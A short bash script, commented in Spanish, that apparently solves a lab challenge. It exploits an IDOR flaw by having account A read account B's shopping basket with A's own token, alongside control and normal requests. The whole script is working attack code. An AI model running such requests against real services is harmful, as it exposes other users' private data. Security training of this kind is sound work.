#!/usr/bin/env bash
# IDOR: la cuenta A lee la cesta de la cuenta B
source "$(dirname "$0")/lib.sh"
A=$(sesion "$EMAIL_A" "$PASS_A"); B=$(sesion "$EMAIL_B" "$PASS_B")
TA=$(token <<<"$A"); TB=$(token <<<"$B"); BA=$(jq .authentication.bid <<<"$A"); BB=$(jq .authentication.bid <<<"$B")
# B añade un producto a su propia cesta (si ya está, no pasa nada)
req "$BASE/api/BasketItems" -H "Authorization: Bearer $TB" -H "$J" -d "{\"ProductId\":1,\"BasketId\":\"$BB\",\"quantity\":1}" >/dev/null
echo "CONTROL sin token, cesta de B -> $(codigo "$BASE/rest/basket/$BB")"
echo "NORMAL  A lee su cesta  -> $(req "$BASE/rest/basket/$BA" -H "Authorization: Bearer $TA" | jq -c '.data|{cesta:.id,UserId}')"
echo "ATAQUE  A lee la de B   -> $(req "$BASE/rest/basket/$BB" -H "Authorization: Bearer $TA" | jq -c '.data|{cesta:.id,UserId,productos:[.Products[].name]}')"
reto "View Basket"
